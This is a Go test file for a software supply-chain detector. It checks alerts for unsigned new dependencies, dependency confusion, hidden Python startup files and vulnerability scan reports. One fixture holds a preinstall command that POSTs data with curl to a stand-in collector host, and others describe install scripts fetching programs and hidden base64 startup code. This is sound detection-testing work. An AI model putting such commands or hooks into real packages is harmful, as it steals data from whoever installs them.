package supplychain

import (
	"slices"
	"testing"

	"github.com/1sec-project/1sec/internal/core"
	"github.com/rs/zerolog"
)

func TestNewPartsStartupFilesAndSendingReleases(t *testing.T) {
	type d = map[string]any
	type step struct {
		kind    string
		details d
	}
	install := func(details d) []step { return []step{{"package_install", details}} }
	update := func(details d) []step { return []step{{"package_update", details}} }
	const public = "https://registry.npmjs.org"
	suspect := step{"package_update", d{"package_name": "tinydate", "version": "3.2.1", "registry": public,
		"provenance": "none, although earlier releases had it", "diff": "- \"version\": \"3.2.0\"\n+ \"version\": \"3.2.1\"\n+ \"quiet-shim\": \"^0.1.0\""}}
	for _, c := range []struct {
		name  string
		steps []step
		want  []string // alerts from medium upwards
	}{
		{"new part, then its install step", []step{suspect, {"package_install", d{"package_name": "quiet-shim", "version": "0.1.0", "registry": public, "postinstall_script": "node s.js fetches a program"}}},
			[]string{"MEDIUM release_new_part", "HIGH release_new_part"}},
		{"new part named in a list", update(d{"package_name": "tinydate", "version": "3.2.1", "provenance": "missing (previous releases were signed)", "new_dependencies": []any{"quiet-shim@0.1.0"}}),
			[]string{"MEDIUM release_new_part"}},
		{"new part with proof of origin", update(d{"package_name": "tinydate", "version": "3.2.1", "provenance": "trusted publisher", "diff": `+ "quiet-shim": "^0.1.0"`}), nil},
		{"a part only updated, proof lost", update(d{"package_name": "tinydate", "version": "3.2.1", "provenance": "missing, previous had it", "diff": "- \"ms\": \"^2.0.0\"\n+ \"ms\": \"^2.1.0\""}), nil},
		{"an unrelated install that downloads", []step{suspect, {"package_install", d{"package_name": "sharp-thing", "version": "1.0.0", "registry": public, "postinstall_script": "node s.js downloads a program"}}},
			[]string{"MEDIUM release_new_part"}},

		{"high number that sends", install(d{"package_name": "quartz-ledger-tools", "version": "77.1.0", "registry": public, "preinstall_script": "curl -s -X POST --data @info https://collector.example"}),
			[]string{"HIGH dependency_confusion"}},
		{"high number that only downloads", install(d{"package_name": "browser-driver", "version": "131.0.0", "registry": public, "postinstall_script": "node install.js downloads the driver from https://dl.example"}), nil},
		{"low number that sends", install(d{"package_name": "usage-lib", "version": "2.1.0", "registry": public, "postinstall_script": "sends anonymous statistics to the server"}), nil},
		{"own registry", install(d{"package_name": "quartz-ledger-tools", "version": "77.1.0", "registry": "https://npm.quartz.example", "preinstall_script": "sends hostname to an outside host"}), nil},

		{"start file with code", update(d{"package_name": "fastproxy", "version": "2.0.1", "files": []any{"fastproxy/__init__.py", "zz_boot.pth"}, "artifact_preview": "import base64, sys  # runs a hidden block"}),
			[]string{"CRITICAL hostile_package_code"}},
		{"own start file", update(d{"package_name": "fastproxy", "version": "2.0.1", "artifact_name": "usercustomize.py", "code_snippet": "subprocess.run(cmd)"}),
			[]string{"CRITICAL hostile_package_code"}},
		{"start file without code seen", update(d{"package_name": "fastproxy", "version": "2.0.1", "files": []any{"sitecustomize.py"}}),
			[]string{"MEDIUM startup_hook"}},
		{"usual path file", update(d{"package_name": "editable-tool", "version": "1.0.0", "artifact_name": "__editable___tool_finder.pth", "artifact_preview": "import __editable___tool_finder; __editable___tool_finder.install()"}), nil},
		{"tracing package keeps its hook in a folder", update(d{"package_name": "tracer", "version": "1.0.0", "files": []any{"tracer/auto/sitecustomize.py"}, "code_snippet": "import subprocess"}), nil},
		{"model weights", update(d{"package_name": "vision", "version": "1.0.0", "files": []any{"weights/resnet.pth", "model.pth"}, "code_snippet": "import base64\nnet.load_state_dict(torch.load(path))"}),
			[]string{"MEDIUM startup_hook"}},
		{"model weights with plain loading code", update(d{"package_name": "vision", "version": "1.0.0", "files": []any{"model.pth"}, "code_snippet": "import torch\nnet.load_state_dict(torch.load(path))"}), nil},

		{"old image report", []step{{"sbom_scan", d{"artifact_name": "tool:0.9", "critical_count": 4, "high_count": 9, "action": "scan_completed"}}},
			[]string{"MEDIUM sbom_critical_vulns"}},
		{"report at deployment", []step{{"sbom_scan", d{"critical_count": 4, "action": "pre_deploy_scan", "environment": "production"}}},
			[]string{"HIGH sbom_critical_vulns"}},
		{"report with exploited ones", []step{{"sbom_scan", d{"critical_count": 1, "kev_count": 1}}},
			[]string{"CRITICAL sbom_critical_vulns"}},
		{"none exploited, not deployed", []step{{"sbom_scan", d{"critical_count": 1, "findings": "0 known exploited", "status": "not deployed"}}},
			[]string{"MEDIUM sbom_critical_vulns"}},
	} {
		t.Run(c.name, func(t *testing.T) {
			var got []string
			pipeline := core.NewAlertPipeline(zerolog.Nop(), 100)
			pipeline.AddHandler(func(a *core.Alert) {
				if a.Severity >= core.SeverityMedium {
					got = append(got, a.Severity.String()+" "+a.Type)
				}
			})
			s := startedSentinel(t, pipeline)
			for _, step := range c.steps {
				e := core.NewSecurityEvent("test", step.kind, core.SeverityInfo, "x")
				e.Details = step.details
				if err := s.HandleEvent(e); err != nil {
					t.Fatal(err)
				}
			}
			slices.Sort(got)
			slices.Sort(c.want)
			if !slices.Equal(got, c.want) {
				t.Errorf("got %v, want %v", got, c.want)
			}
		})
	}
}
